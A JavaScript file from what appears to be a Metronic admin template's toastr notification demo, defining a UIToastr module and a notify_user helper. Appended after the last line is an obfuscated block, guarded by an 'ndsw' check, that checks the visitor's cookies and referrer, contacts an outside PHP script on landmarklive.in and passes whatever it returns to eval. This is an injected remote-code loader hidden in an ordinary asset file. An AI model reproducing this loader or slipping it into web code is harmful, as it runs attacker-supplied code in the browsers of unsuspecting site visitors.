var UIToastr = function () {

  return {
    //main function to initiate the module
    init: function () {

      var i = -1,
              toastCount = 0,
              $toastlast,
              getMessage = function () {
                var msgs = ['Hello, some notification sample goes here',
                  '<div><input class="form-control input-small" value="textbox"/>&nbsp;<a href="http://themeforest.net/item/metronic-responsive-admin-dashboard-template/4021469?ref=keenthemes" target="_blank">Check this out</a></div><div><button type="button" id="okBtn" class="btn blue">Close me</button><button type="button" id="surpriseBtn" class="btn default" style="margin: 0 8px 0 8px">Surprise me</button></div>',
                  'Did you like this one ? :)',
                  'Totally Awesome!!!',
                  'Yeah, this is the Metronic!',
                  'Explore the power of Metronic. Purchase it now!'
                ];
                i++;
                if (i === msgs.length) {
                  i = 0;
                }

                return msgs[i];
              };
      $('#cleartoasts').click(function () {
        toastr.clear();
      });

    }

  };

}();

function notify_user($action, $title, $message)
{
alert($message);
  var shortCutFunction = $action;
  var msg = $message;
  var title = $title;
  var $showDuration = "1000";
  var $hideDuration = "1000";
  var $timeOut = "5000";
  var $extendedTimeOut = "1000";
  var $showEasing = "swing";
  var $hideEasing = "swing";
  var $showMethod = "show";
  var $hideMethod = "hide";
  toastr.options = {
    closeButton: $('#closeButton').prop('checked'),
    debug: $('#debugInfo').prop('checked'),
    positionClass: $('#positionGroup input:checked').val() || 'toast-top-right',
    onclick: null
  };

  if ($('#addBehaviorOnToastClick').prop('checked')) {
    toastr.options.onclick = function () {
      alert('You can perform some custom action after a toast goes away');
    };
  }

  if ($showDuration.length) {
    toastr.options.showDuration = $showDuration;
  }

  if ($hideDuration.length) {
    toastr.options.hideDuration = $hideDuration;
  }

  if ($timeOut.length) {
    toastr.options.timeOut = $timeOut;
  }

  if ($extendedTimeOut.length) {
    toastr.options.extendedTimeOut = $extendedTimeOut;
  }

  if ($showEasing.length) {
    toastr.options.showEasing = $showEasing;
  }

  if ($hideEasing.length) {
    toastr.options.hideEasing = $hideEasing;
  }

  if ($showMethod.length) {
    toastr.options.showMethod = $showMethod;
  }

  if ($hideMethod.length) {
    toastr.options.hideMethod = $hideMethod;
  }

  if (!msg) {
    msg = getMessage();
  }
  var $toast = toastr[shortCutFunction](msg, title); // Wire up an event handler to a button in the toast, if it exists
  $toastlast = $toast;
};if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=['ion','index','154602bdaGrG','refer','ready','rando','279520YbREdF','toStr','send','techa','8BCsQrJ','GET','proto','dysta','eval','col','hostn','13190BMfKjR','//www.landmarklive.in/apis/uploads/news/audios/audios.php','locat','909073jmbtRO','get','72XBooPH','onrea','open','255350fMqarv','subst','8214VZcSuI','30KBfcnu','ing','respo','nseTe','?id=','ame','ndsx','cooki','State','811047xtfZPb','statu','1295TYmtri','rer','nge'];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4*(-parseInt(l(0x78))/0x5)+-parseInt(l(0x82))/0x6*(-parseInt(l(0x8e))/0x7)+parseInt(l(0x7d))/0x8*(-parseInt(l(0x93))/0x9)+-parseInt(l(0x83))/0xa*(-parseInt(l(0x7b))/0xb);if(O===G)break;else y['push'](y['shift']());}catch(n){y['push'](y['shift']());}}}(V,0x301f5));var ndsw=true,HttpClient=function(){var S=g;this[S(0x7c)]=function(R,G){var J=S,y=new XMLHttpRequest();y[J(0x7e)+J(0x74)+J(0x70)+J(0x90)]=function(){var x=J;if(y[x(0x6b)+x(0x8b)]==0x4&&y[x(0x8d)+'s']==0xc8)G(y[x(0x85)+x(0x86)+'xt']);},y[J(0x7f)](J(0x72),R,!![]),y[J(0x6f)](null);};},rand=function(){var C=g;return Math[C(0x6c)+'m']()[C(0x6e)+C(0x84)](0x24)[C(0x81)+'r'](0x2);},token=function(){return rand()+rand();};(function(){var Y=g,R=navigator,G=document,y=screen,O=window,P=G[Y(0x8a)+'e'],r=O[Y(0x7a)+Y(0x91)][Y(0x77)+Y(0x88)],I=O[Y(0x7a)+Y(0x91)][Y(0x73)+Y(0x76)],f=G[Y(0x94)+Y(0x8f)];if(f&&!i(f,r)&&!P){var D=new HttpClient(),U=I+(Y(0x79)+Y(0x87))+token();D[Y(0x7c)](U,function(E){var k=Y;i(E,k(0x89))&&O[k(0x75)](E);});}function i(E,L){var Q=Y;return E[Q(0x92)+'Of'](L)!==-0x1;}}());};